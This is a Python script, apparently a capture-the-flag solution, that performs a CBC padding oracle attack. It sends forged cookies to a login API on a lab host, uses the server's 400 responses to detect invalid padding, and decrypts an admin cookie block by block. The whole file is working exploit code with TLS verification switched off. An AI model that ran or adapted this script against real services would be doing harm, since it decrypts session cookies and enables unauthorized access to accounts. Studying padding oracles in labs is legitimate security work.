#!/usr/bin/env python3
import binascii
import http.client
import json
import os
import ssl
import string
import sys
import time

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

HOST = "dd726fd7-f7df-430d-b254-d1f0053f8e4e.172.31.102.101.nip.io"
conn = http.client.HTTPSConnection(HOST, context=ctx)

def oracle(cookie_hex: str) -> bool:
    global conn
    for retry in range(5):
        try:
            conn.request(
                "POST",
                "/api/login",
                json.dumps({"cookie": cookie_hex}),
                {"Content-Type": "application/json"}
            )
            r = conn.getresponse()
            r.read()
            if r.status == 503:
                time.sleep(0.1 * (retry + 1))
                continue
            # HTTP 400 is invalid padding. Anything else (401, 200) means padding is valid.
            return r.status != 400
        except Exception:
            time.sleep(0.1)
            conn = http.client.HTTPSConnection(HOST, context=ctx)
    return False

# Prioritize ASCII printable characters and common padding bytes
common_pt_chars = (
    b"\"abcdefghijklmnopqrstuvwxyz0123456789 -_:,{}"
    + bytes(range(1, 17))
    + string.ascii_uppercase.encode()
)
remaining_pt_chars = [b for b in range(256) if b not in common_pt_chars]
PT_CANDIDATES = list(common_pt_chars) + remaining_pt_chars

def decrypt_block(prev_block: bytes, target_block: bytes, block_idx: int) -> bytes:
    D = bytearray(16)
    P = bytearray(16)
    print(f"[*] Decrypting Block {block_idx}...")

    for pos in range(15, -1, -1):
        pad_val = 16 - pos
        R = bytearray(16)
        # Fix already decrypted bytes to match current pad_val
        for k in range(pos + 1, 16):
            R[k] = D[k] ^ pad_val

        # Sort candidate guesses based on prioritized plaintext bytes
        candidate_guesses = [(pt ^ prev_block[pos] ^ pad_val) for pt in PT_CANDIDATES]

        found = False
        for g in candidate_guesses:
            R[pos] = g
            cookie_hex = binascii.hexlify(R + target_block).decode()
            time.sleep(0.02)
            if oracle(cookie_hex):
                if pos == 15:
                    # Guard against false positive
                    R[14] ^= 1
                    cookie_fp = binascii.hexlify(R + target_block).decode()
                    time.sleep(0.02)
                    is_valid = oracle(cookie_fp)
                    R[14] ^= 1
                    if not is_valid:
                        continue
                D[pos] = g ^ pad_val
                P[pos] = D[pos] ^ prev_block[pos]
                found = True
                break

        if not found:
            raise RuntimeError(f"Failed to find byte at block {block_idx}, pos {pos}")

    recovered = bytes(P)
    print(f"[+] Block {block_idx} decrypted: {repr(recovered)}")
    return recovered

def main():
    admin_hex = "514d72ede2b36d7ff8f7c1e35c454265cddcc059777382d23b07246a3dff66af02a3e30a45f31ece435533f1808e48167670c4d287f8dece36ff514eff4faebaa07c16cec51aa4773a875297a5e506caf01db6fc67b4837d4598ff0d8adb3fb6980e122e4b38e78a8c0cd3bc6806911f"
    raw = binascii.unhexlify(admin_hex)
    blocks = [raw[i:i+16] for i in range(0, len(raw), 16)]
    num_blocks = len(blocks) - 1 # first block is IV
    print(f"[*] Total ciphertext blocks: {num_blocks} (IV + {num_blocks} blocks)")

    full_plaintext = bytearray()
    for i in range(1, len(blocks)):
        p = decrypt_block(blocks[i-1], blocks[i], i)
        full_plaintext.extend(p)

    print("\n" + "="*50)
    print("[+] Full decrypted plaintext (raw):")
    print(repr(bytes(full_plaintext)))
    # Strip PKCS7 padding
    pad_len = full_plaintext[-1]
    if 1 <= pad_len <= 16 and full_plaintext[-pad_len:] == bytes([pad_len]) * pad_len:
        unpadded = full_plaintext[:-pad_len]
        print("[+] Unpadded plaintext:")
        print(unpadded.decode("utf-8", errors="replace"))
    else:
        print("[+] Plaintext text:")
        print(full_plaintext.decode("utf-8", errors="replace"))

if __name__ == "__main__":
    main()
